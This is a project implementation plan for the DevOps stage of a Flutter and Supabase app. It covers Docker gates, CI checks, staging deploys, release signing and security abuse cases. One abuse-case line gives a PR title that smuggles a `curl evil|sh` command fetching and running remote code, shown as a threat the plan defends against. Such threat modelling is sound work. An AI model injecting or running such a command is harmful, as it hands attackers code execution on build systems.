# Implementation Plan: Stage 0, `devops`

> Source: [SPEC-devops.md](../specs/SPEC-devops.md), [WORKFLOW.md](../specs/WORKFLOW.md) · Tasks: [todo.md](todo.md) · Developer's steps: [interventions.md](interventions.md)
> Status: Slices 1 and 2 are done (plan approved 2026-11-19). **The rest was re-cut into lanes and approved by the developer on 2026-12-22.** Building starts at P1, in a separate session.

## Overview

Stage 0 makes the repo reproducible and gated before any feature code exists. The app stays the `flutter create` template. By the end:
- one Docker image runs the quality gate on the laptop and in CI
- the `flutter` and `rules` checks are required on `dev` and `main`
- a local Supabase project has a guard test that fails if any table is missing RLS
- merging into `dev` deploys migrations to staging (production comes at [launch](../specs/SPEC-devops.md#launch-production))
- a `v*` tag builds a draft release with a signed APK and the web bundle

Slices 1 and 2 built the Docker gate and the `flutter` check. What's left is a short cleanup, three parallel lanes and the stage close.

## Starting point (verified 2026-12-22)

- **Git:** `dev` is at `01c5cfa` (PR #6, the new specs). `main` still has only the template (PR #1). No tags or releases.
- **CI:** `flutter` is green on `dev`, about 6 minutes per run.
- **GitHub:** rulesets `Dev PR` (27693808, squash only) and `Main PR` (27693785, merge commits only) both require `flutter`. No environments, no secrets.
- **An uncommitted todo prototype sits in the main checkout.** A session on 2026-12-22 wrote it from Supabase's onboarding prompt: `lib/main.dart`, `pubspec.yaml`, `pubspec.lock` and `supabase/`.
  - It isn't in any spec, and its migration grants `anon` every privilege on `todos`. Merged into `dev`, `deploy-db` would apply it to staging.
  - Its local stack is running and holds ports 54321–54327, which lane A needs.
  - The checkout is linked to the hosted project, so a bare `--remote` in any `supabase` command would target it.
- **Staging exists:** the developer created `finance_tracker` (ref `quvwdefoeysoxhjpzxrw`, `us-east-1`) for this app on 2026-12-22. SPEC.md still says there is no project. Nothing has been pushed to it. The Supabase connector is refused on it, so agents can't inspect it; deploy evidence comes from the Actions logs.
- **Laptop:** Flutter 3.47.6, Supabase CLI 3.7.0, Docker running, JDK 21, `adb`.
- **Supabase CLI 3.7.0** (read from `--help`, plus what it generated for the prototype):
  - `supabase db advisors` has `--fail-on` (none, info, warn, error)
  - **`supabase db lint` has `--fail-on` too, and both default to `none`:** without the flag they print findings and exit 0, so the spec's plain `supabase db lint` could never fail the `rules` job
  - `supabase init` writes `supabase/config.jsonc`, not the `config.toml` the specs name, and takes `project_id` from the folder name
  - the generated config **fails our secret scan**: two refresh-token settings match one of its plain-word patterns
- **Pins:**

| Item | Version | Pin |
|---|---|---|
| `ubuntu` | 24.04 | `sha256:73b999393d07f2bf65a40373778a44dc9a6d54ad7718d29247d8ff9413c4d6a8` |
| `nginxinc/nginx-unprivileged` | stable-alpine | `sha256:f5116ed4606f3eb015dd4a8e28cb9b351476dc0ad4bc6e9f93b19cec130cdf03` |
| `actions/checkout` | v7.0.1 | `3d3c42e5aac5ba805825da76410c181273ba90b1` |
| `docker/setup-buildx-action` | v4.4.1 | `f87e5991a6d7451dcb8d9637bfbc97413f497069` |
| `docker/build-push-action` | v7.4.0 | `c3c9e263c25d99ce0380d002d59b67737d91b0dc` |
| `actions/upload-artifact` | v7.0.2 | `cf430e030ddbb5b0abf93d22962f4752f3646cd9` |
| `supabase/setup-cli` | v3.2.0 | `689adcfb80d947100a1eab127289b97d1fb07b13` |
| Supabase CLI | 3.7.0 | through `setup-cli`'s `version:` input |
| Android command-line tools | 15859902 | zip SHA-256 in the Dockerfile |

## Decisions

**Standing, from the 2026-11-19 plan:**
- Five GitHub Actions and the Supabase CLI, pinned as above. Releases use the `gh` CLI that runners already have.
- The release job runs in the `production` environment, so every tag waits for the developer before the keystore is decoded.
- No layer cache in CI (2026-11-20). `ci-report` exports coverage from the gate's own build.
- PR titles and other untrusted values reach scripts through `env:`, never `${{ }}` inside `run:`.
- Dependabot PRs target `dev`.
- The integration-test step of `rules` waits for the first module that adds `test/integration/` (Stage 2).
- Each check becomes required as soon as it's green.
- Version stays `0.0.0+1`; the release workflow passes `--build-number` from the run number.
- Task 1's spec corrections are in the specs since PR #3.

**New in this re-cut** (approved with the plan, 2026-12-22):
1. **The prototype is parked, not deleted:** P1 stops its stack, unlinks the checkout and commits the files to a local branch, `wip/todos-prototype`, which is never pushed. Lane A starts `supabase/` from a clean `supabase init`. Stage 1 and 2 can still borrow from it.
2. **Staging is `finance_tracker`.** The spec allows any name, so there's no project to create.
3. **`rules` runs `supabase db lint --fail-on warning` and `supabase db advisors --fail-on warn`.** `warn` leaves out info-level findings such as unused indexes, which a freshly built database always has. Lint also takes `--ignore '42883:extensions.grant_pg_net_api_access(name, regprocedure[])'`: Supabase's own function creates the one it calls at run time (found by lane A).
4. **`supabase/config.jsonc` replaces `config.toml`** in the specs, since that's what the pinned CLI writes.
5. **The secret scan stays as strict as it is.** Lane A leaves the two refresh-token settings out of the config and confirms that the defaults are the same. Loosening the pattern would be ask-first.
6. **No throwaway `v0.0.0-rc.1` tag.** Only the developer pushes tags now, so a rehearsal would cost an extra round trip. Lane C rehearses the release commands locally with a throwaway keystore instead, and `v0.0.0` is the first real run.
7. **Deploys use an explicit ref, never a bare `--remote`,** and pass the database password with `--password`, as the pinned CLI documents. If the scoped token isn't available or is refused, lane C uses the session-pooler connection string built from the ref and password already stored. It needs no token, but it does need the pooler host from the dashboard's Connect panel (found by lane C: the host can't be built from the ref), so it isn't built unless the token fails.
8. **The phone's upgrade check moves to `v0.1.0`.** AC-OPS-11 asks for an install over the previous build, but `v0.0.0` is the first one signed with the upload key.

Decisions 2, 3, 4 and 8 change the specs. P2 makes those edits before any lane starts.

## Done

### Slice 1: `feat/devops-gate`, the Docker quality gate
- [x] Task 1: Spec corrections, Flutter pin, version, lockfile, `.gitignore`
- [x] Task 2: Dockerfile `toolchain` stage and `.dockerignore`
- [x] Task 3: `ci` stage, coverage script, `integration` tag

**Checkpoint 1:**
- [x] `docker build --target ci .` is green on a fresh clone
- [x] REVIEW written → you commit, open a PR, squash-merge (PR #3, merged 2026-11-20)

**Security:**
- **Trust boundaries:** everything the toolchain downloads (Docker Hub, the Flutter repo, Google's SDK zips, the Ubuntu archive); the Docker build context.
- **Worth attacking:** the toolchain, which builds every APK.
- **Abuse cases:**
  - a moved tag or a swapped image brings in other code → digest, commit and SHA-256 checks
  - `config/local.json` or `key.properties` ends up in a layer → `.dockerignore`, verified with `find` in the image
  - the build runs as root → the `dev` user

### Slice 2: `feat/devops-ci`, the `flutter` check
- [x] Task 4: `tool/secret_scan.sh` and `tool/check_pins.sh`
- [x] Task 5: `build-web` and `web` stages, `nginx.conf`, config placeholders, smoke script
- Task 6: `ci.yml` job `flutter`, plus `dependabot.yml`. Merged in PR #4; its two open checks are now P3 (throwaway PR) and S2 (Dependabot)

**Checkpoint 2:**
- [x] The slice PR shows `flutter` green (PR #4, merged 2026-11-20)
- Throwaway PRs (AC-OPS-3, AC-OPS-5) → P3
- [x] You make `flutter` a required check in both rulesets (decided 2026-11-19: each check is required as soon as it's green)

**Security:**
- **Trust boundaries:** public PRs from forks, Dependabot PRs, third-party Actions, the browser loading the web image.
- **Worth attacking:** the CI token, and the web page's script origin.
- **Abuse cases:**
  - a fork PR prints secrets → `pull_request` only, `contents: read`, no secrets
  - a PR title like `` feat: x`curl evil|sh` `` → passed through `env:`
  - a re-tagged Action → SHA pins enforced by `check_pins.sh`
  - injected script or framing on the web page → CSP `'self'`, `frame-ancestors 'none'`, `nosniff`
  - nginx as root → the unprivileged image

**Specs for the new workflow:** merged as PR #6 on 2026-12-22, which covers "commit the new specs" in the spec's lane table.

<a id="whats-left"></a>
## What's left

Tasks have lane ids now: old Task 7 → A1, 8 → A2, 9 → B1 and B2, 10 → C1, 11 → C2, 12 → S1 and S2.

```
plan approved ─► P1 ─► P2 merged ─┬─► A1 ─► A2 ─► merge ─────────┐
                        │         ├─► B1 ─► B2 ─► merge ─────────┤
                        └─► P3    └─► C1, C2 written, reviewed ──┴─► merge C ─► S1 ─► S2
I-1, steps 1–5 (developer) ──────────────────────────────────────┘
```

### Lane map

| Lane | Branch | Who | Tasks | Owns | ACs |
|---|---|---|---|---|---|
| Before the lanes | `fix/devops-prep` | orchestrator | P1, P2, P3 | `tool/secret_scan.sh`, `.gitignore`, `.dockerignore`, `.claude/` | AC-OPS-1, AC-OPS-3, AC-OPS-5 |
| A: Supabase (migration lane) | `feat/devops-supabase` | lane agent | A1, A2 | `supabase/`, `.github/workflows/ci.yml` | AC-OPS-4, AC-OPS-6 |
| B: Android | `feat/devops-android` | lane agent | B1, B2 | `android/` | AC-OPS-8 (key files), AC-OPS-9 |
| C: Delivery | `feat/devops-delivery` | lane agent | C1, C2 | `.github/workflows/deploy-db.yml`, `.github/workflows/release.yml`, `config/staging.json` | AC-OPS-10, AC-OPS-12 |
| Close | — | orchestrator, then the developer | S1, S2 | — | AC-OPS-11, AC-OPS-13, AC-OPS-14 |

**Merge order:** P2 first. A and B in whichever order they finish. **C last**, after:
- A, because `supabase db push` needs the `supabase/` folder
- B, because the release build needs its signing config
- I-1 steps 1–5, because merging C starts the first staging deploy

Once A is merged, B and C need `rules` green too: update the branch and wait for CI.

**Contract between B and C.** Fixed here, so C can write the release job before B merges:

| Env var | Meaning |
|---|---|
| `ANDROID_KEYSTORE_PATH` | path to the keystore file; CI decodes `ANDROID_KEYSTORE_BASE64` to it |
| `ANDROID_KEYSTORE_PASSWORD` | keystore password |
| `ANDROID_KEY_ALIAS` | key alias |
| `ANDROID_KEY_PASSWORD` | key password |

**Shared resources:**
- **Local stack:** lane A holds it. C1's dry run takes the lock from WORKFLOW.md section 3.
- **Docker builds:** P2, B2 and C2 each need local builds, one at a time:
  ```bash
  flock /tmp/wmmt-docker.lock docker build --target ci .
  ```

### Security

| Slice | Trust boundaries | Worth attacking | Abuse cases → control |
|---|---|---|---|
| Before the lanes | what enters the repo | the secret scan itself | the edited scan stops catching secrets → P3's canary runs against the edited script · leftover CLI state gets committed → `.gitignore` covers `supabase/.temp/` · the prototype's migration reaches staging → it stays on an unpushed branch |
| A: Supabase | the CLI and the images it pulls; `config.jsonc` is public | the `rules` check, since later modules rely on it | a migration forgets RLS or `security_invoker` → the guard test fails · lint or advisors print a problem and pass anyway → `--fail-on`, proven with a bad object · a secret in the config → `env()` references only, plus the scan |
| B: Android | the upload keystore; the phone's network | the signing key | the keystore or `key.properties` gets committed or baked into an image → ignore files, `find` in the image · cleartext reaches release → the config exists only in `src/debug`, checked in the merged release manifest · a debug-signed release reaches a phone → no fallback to the debug key |
| C: Delivery | GitHub environment secrets, hosted staging, the release job | the database password, the access token, the keystore | a workflow on another branch reads the secrets → environment branch and tag rules, plus the reviewer on `production` · the keystore shows up in logs or stays on disk → decoded under `$RUNNER_TEMP`, never echoed, deleted in an `always()` step · a deploy hits the wrong project → explicit ref, token limited to one project |
| Close | the merge into `main`, the published release | the APK family members will trust | an agent releases on its own → only the developer merges, tags, approves and publishes · a wrongly signed APK → `apksigner verify` before publishing |

Every PR here touches SQL, workflows, Docker, Android config or the scan, so each one gets a security review as well as the code review.

### Interventions this stage

| Id | What | When | Blocks |
|---|---|---|---|
| — | approve this plan | done 2026-12-22 | — |
| [I-1](interventions.md) | staging password and token, both GitHub environments, the upload key; later, `rules` as a required check | steps 1–5 now, step 6 after A merges | merging C; the stage close |
| I-2 | stage close: merge, tag, approve, publish, phone install, plus the Stage 1 plan | written in S1 | Stage 1 merges |

### Acceptance criteria coverage

| AC | Already proven | Left |
|---|---|---|
| AC-OPS-1 | laptop half (Task 1) | Docker half: P2 |
| AC-OPS-2 | Task 3; every CI run since PR #4 | — |
| AC-OPS-3 | local half (Task 3) | CI half: P3 |
| AC-OPS-4 | `flutter` half (PR #4) | `rules` half: A2 |
| AC-OPS-5 | — | P3 |
| AC-OPS-6 | — | A1 (local), A2 (CI) |
| AC-OPS-7 | Task 5; CI smoke test | — |
| AC-OPS-8 | config and env files (Task 5) | key files and `docker history`: B2 |
| AC-OPS-9 | — | B1 |
| AC-OPS-10 | — | staging: C1. Production: launch |
| AC-OPS-11 | — | S2; upgrade install at `v0.1.0` |
| AC-OPS-12 | `ci.yml` (Task 6) | A2, C1, C2 |
| AC-OPS-13 | — | S2: Dependabot reads its config from `main` |
| AC-OPS-14 | `flutter` required, merge commits on `main` | `rules` required: I-1 step 6, checked in S1 |

## Risks and mitigations

| Risk | Impact | Mitigation |
|---|---|---|
| Something writes to staging outside CD, since the laptop is logged in and linked | High | P1 unlinks; no command uses a bare `--remote`; agents never write to a hosted project |
| The upload keystore is lost | High | I-1 has it backed up before anything is signed with it; I-2 asks again |
| The release workflow fails on its first real tag | Med | local rehearsal in C2; a failed run publishes nothing, and the brief says how to retry |
| Scoped Supabase tokens are in public alpha and may be missing from the account | Med | the pooler connection string (decision 7), never a full-access token |
| The default advisors or lint already report something on an empty stack | Low | A1 records the baseline first; an exception needs a reason in the PR |
| `supabase start` is slow or flaky on the runner | Low | leave out services the tests don't use; a job timeout |
| The free staging project pauses during quiet weeks | Low | KI-1: the deploy fails loudly, and the developer restores it |

## Open questions

None block the work. The eight decisions above were approved with the plan.
